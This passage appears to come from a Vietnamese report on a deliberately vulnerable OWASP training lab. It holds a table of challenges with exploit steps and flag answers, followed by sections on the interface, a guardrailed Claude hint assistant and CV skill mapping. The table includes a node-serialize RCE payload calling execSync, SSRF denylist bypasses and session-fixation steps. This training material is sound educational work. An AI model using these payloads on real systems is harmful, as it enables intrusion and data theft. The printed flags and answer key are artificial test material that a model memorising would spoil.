| 23 | **A07**<br>*(Easy)* | **Brute-force đăng nhập — Không khoá tài khoản**<br>`a07-brute-force-login` | `POST /api/challenges/a07-brute-force-login/login` | Viết script thử lần lượt các mật khẩu phổ biến (vd 123456, password, password123, qwerty, ...) cho username=bob. → Gọi POST /login liên tục cho tới khi nhận được response thành công. | `FLAG{a07_no_lockout_bruteforce_success}` |
| 24 | **A07**<br>*(Hard)* | **Session Fixation — Chiếm phiên nạn nhân**<br>`a07-session-fixation` | `GET /api/challenges/a07-session-fixation/init?labsid=ATTACKER123` | GET /init?labsid=ATTACKER123 — "cài" sẵn một session id do bạn chọn. → POST /simulate-victim-login kèm cookie/param labsid=ATTACKER123 — mô phỏng nạn nhân bấm link của bạn rồi đăng nhập bình thường (tài khoản "victim"). → GET /account với cùng labsid=ATTACKER123 — bạn sẽ thấy mình "là" victim. | `FLAG{a07_session_fixation_hijacked_victim}` |
| 25 | **A07**<br>*(Medium)* | **Token reset mật khẩu đoán được**<br>`a07-predictable-reset-token` | `POST /api/challenges/a07-predictable-reset-token/forgot` | POST /forgot với username=alice -> xem devToken + formulaHint. → Tự tính token cho admin: md5("reset:admin"). → GET /reset?username=admin&token=<token admin bạn tính>. | `FLAG{a07_predictable_password_reset_token}` |
| 26 | **A08**<br>*(Hard)* | **Insecure Deserialization -> RCE**<br>`a08-insecure-deserialization` | `POST /api/challenges/a08-insecure-deserialization/profile` | Tạo payload dạng: {"rce":"_$$ND_FUNC$$_function(){return require('child_process').execSync('cat /app/flags/a08-insecure-deserialization.txt').toString();}()"} → Gửi TOÀN BỘ object trên dưới dạng CHUỖI (đã JSON.stringify) vào trường "profile" của request. | `FLAG{a08_node_serialize_rce_pwned}` |
| 27 | **A08**<br>*(Easy)* | **License có chữ ký nhưng không được kiểm tra**<br>`a08-unsigned-blob` | `GET /api/challenges/a08-unsigned-blob/license` | GET /license để lấy blob base64. → Decode -> đổi "plan":"free" thành "plan":"enterprise" -> encode lại. → POST /activate với license đã sửa. | `FLAG{a08_integrity_not_verified_tampered_blob}` |
| 28 | **A08**<br>*(Medium)* | **HMAC với khoá do client tự chọn**<br>`a08-client-hmac-key` | `POST /api/challenges/a08-client-hmac-key/verify-token` | Tính cục bộ: h = HMAC-SHA256('{"role":"admin"}', 'mykey') (hex). → POST /verify-token với data, key="mykey", hmac=h. | `FLAG{a08_client_chosen_hmac_key_forged_sig}` |
| 29 | **A09**<br>*(Medium)* | **So sánh: Không log vs Có log & cảnh báo**<br>`a09-logging-monitoring` | `POST /api/challenges/a09-logging-monitoring/monitored-login` | Gửi 5+ request sai liên tiếp tới /vulnerable-login — kiểm tra không có cách nào để biết bạn vừa bị tấn công. → Gửi 5+ request sai liên tiếp tới /monitored-login (đặt cùng header X-Actor-Id cho các request để chúng được tính chung một "kẻ tấn công"). → GET /alerts để xem log & cảnh báo được ghi lại. | `FLAG{a09_detected_bruteforce_via_logs}` |
| 30 | **A09**<br>*(Easy)* | **Log Injection — Chèn dòng log giả bằng xuống dòng**<br>`a09-log-injection` | `POST /api/challenges/a09-log-injection/login` | POST /login với username chứa \n rồi tới một dòng [AUDIT] giả. → GET /logs để thấy dòng [AUDIT] giả đã xuất hiện. | `FLAG{a09_crlf_log_injection_forged_entry}` |
| 31 | **A09**<br>*(Hard)* | **Điều tra log — Tìm IP đã xâm nhập**<br>`a09-incident-triage` | `GET /api/challenges/a09-incident-triage/access-logs` | GET /access-logs để lấy toàn bộ log. → Gom theo IP: tìm IP có nhiều FAIL với user=admin rồi có một SUCCESS. → POST /report-incident với ip đó. | `FLAG{a09_correlated_logs_found_the_breach}` |
| 32 | **A10**<br>*(Medium)* | **SSRF — Với tới service nội bộ qua tính năng tải ảnh**<br>`a10-ssrf-fetch-image` | `POST /api/challenges/a10-ssrf-fetch-image/fetch-image` | Thử fetch một URL public bình thường trước để xem hành vi gốc (vd https://example.com). → Thử fetch http://internal-service:9090/ — service này không có tên miền/IP nào bạn truy cập trực tiếp được. → Thử fetch http://internal-service:9090/secret để lấy flag. | `FLAG{a10_ssrf_reached_internal_service}` |
| 33 | **A10**<br>*(Easy)* | **SSRF tới endpoint nội bộ chỉ cho loopback**<br>`a10-ssrf-localhost` | `POST /api/challenges/a10-ssrf-localhost/fetch` | POST /fetch với url trỏ tới chính endpoint nội bộ qua localhost. → Đọc flag trong bodyPreview. | `FLAG{a10_ssrf_to_localhost_internal_endpoint}` |
| 34 | **A10**<br>*(Hard)* | **Vượt denylist SSRF bằng biến thể địa chỉ IP**<br>`a10-ssrf-filter-bypass` | `POST /api/challenges/a10-ssrf-filter-bypass/fetch-safe` | Thử url = http://127.0.0.1:5000/... -> bị chặn. → Dùng biến thể: http://0.0.0.0:5000/.../internal/admin hoặc http://127.0.0.2:5000/.../internal/admin. | `FLAG{a10_denylist_bypass_via_ip_obfuscation}` |

---

## Chương 4: Kết quả đạt được — Giao diện và Luồng hoạt động của sản phẩm cuối cùng

### 4.1. Giao diện VulnLab Dashboard & Trang Lý thuyết

![Giao diện VulnLab Dashboard](./docs/images/fig2_dashboard_ui.png)

### 4.2. Không gian thực hành Challenge Detail & HTTP Request Console

- **HTTP Console 2 cột:** Chỉnh sửa trực tiếp Method, URI, Headers JSON, Body; xem nhật ký phản hồi theo mã màu trạng thái HTTP, xuất lệnh **`Copy as cURL`** và tự động điền `FLAG{...}` khi khai thác thành công.
- **4 phân vùng hỗ trợ học tập:** Xác thực Flag phía máy chủ, Gợi ý mở tuần tự kèm trợ lý AI Claude, Trình xem mã nguồn Backend trực tiếp (White-box) và Phân tích lời giải / cách vá lỗi.

![Giao diện Challenge Detail và HTTP Console](./docs/images/fig3_challenge_detail_ui.png)

---

## Chương 5: Ứng dụng thực tiễn Trí tuệ nhân tạo (AI) vượt xa thuần Chat hỏi đáp

![Mô hình ứng dụng Agentic AI và Guardrailed LLM](./docs/images/fig4_ai_workflow.png)

### 5.1. Nhúng AI có rào chắn System Prompt trực tiếp vào sản phẩm (`backend/src/routes/hint.js`)

- **Đóng gói ngữ cảnh động (`hintsShown`):** Truyền tự động tên bài, nhóm OWASP, kịch bản và danh sách các gợi ý tĩnh học viên đã mở lên Anthropic Claude API (`/v1/messages`).
- **System Prompt Guardrails chống lộ đáp án:** Ràng buộc cứng cấm tiết lộ `FLAG{...}` dưới mọi hình thức (kể cả khi người dùng tìm cách lách luật hoặc viện lý do chấm điểm), cấm đưa payload ăn sẵn, giới hạn câu trả lời Socratic dưới 120 từ.
- **Cờ cấu hình an toàn (`ENABLE_CLAUDE_HINTS`):** Giữ kín khóa API trên máy chủ Backend và đảm bảo hệ thống chạy độc lập 100% khi ngoại tuyến.

### 5.2. Ứng dụng Agentic AI Workflow & Kiểm toán mã nguồn hai chiều trong IDE

1. **Multi-file Context Orchestration:** Đồng bộ hóa tự động 34 mã định danh xuyên suốt `routes/*.js`, `flags.js`, `SOURCE_MAP` (`source.js`), `index.js` và `challenges.js`.
2. **Rule & Skill-Driven Dual-Pass Audit:** Rà soát kép dựa trên bộ quy tắc khóa phạm vi cục bộ (`127.0.0.1`) — vừa xác minh từng lỗ hổng mục tiêu bám sát đặc tả OWASP, vừa khóa chặt các lỗi ngoài ý muốn trên khung nền tảng.
3. **Human-in-the-Loop Verification:** Kiểm chứng thực nghiệm 100% mã CVE (`npm audit`), toán tử lật bit AES-CTR, truy vấn SQL và phản hồi Flag trực tiếp trên container thực tế.

---

## Chương 6: Bảng đối chiếu năng lực Web Pentester (CV Traceability) và Kết luận

| Hạng mục kỹ năng trên CV Web Pentester | Minh chứng PoC & Mã nguồn tương ứng trong dự án |
| :--- | :--- |
| **Khai thác CVE thực tế & Phụ thuộc lỗi thời** | `node-serialize@0.0.4` (`CVE-2017-5941` — mục `3.1.11`), `lodash@4.17.4` Prototype Pollution (`CVE-2018-3721` / `CVE-2019-10744` — mục `3.1.9`) & Template Injection (`3.1.10`). |
| **SQL Injection (UNION / Blind) & Command Injection** | UNION 3 cột rút bảng `app_secrets` (`3.1.5`), suy diễn từng ký tự qua kênh Boolean 1-bit (`3.1.6`) và chèn tham số lệnh Ping (`a03-cmd-injection`). |
| **Tấn công Mật mã học & Token phiên (AES-CTR / JWT)** | Lật bit XOR tại offset `5..9` trên AES-256-CTR dùng IV tĩnh thiếu MAC (`3.1.4`), vét cạn khóa HS256 giả mạo JWT admin (`3.1.3`). |
| **SSRF nội mạng & Vượt bộ lọc Denylist** | Truy cập container ẩn `http://internal-service:9090/secret` (`a10-ssrf-fetch-image`) và vượt bộ lọc chuỗi bằng `127.0.0.2` / `0.0.0.0` (`3.1.12`). |
| **Phân quyền, Cấu hình CORS & Logic nghiệp vụ** | IDOR (`a01-idor`), Mass Assignment (`3.1.1`), giả mạo `X-Forwarded-For` (`3.1.2`), bỏ qua bước thanh toán (`3.1.7`) và Reflected Origin CORS + Credentials (`3.1.8`). |
| **White-box Code Review & Tư vấn bản vá (Remediation)** | Tích hợp `SOURCE_MAP` Source Viewer; biên soạn đầy đủ phân tích Root Cause và bản vá Secure Coding (Parameterized SQL, AES-GCM, DTO Allowlist, CIDR SSRF check) cho cả 34 bài. |
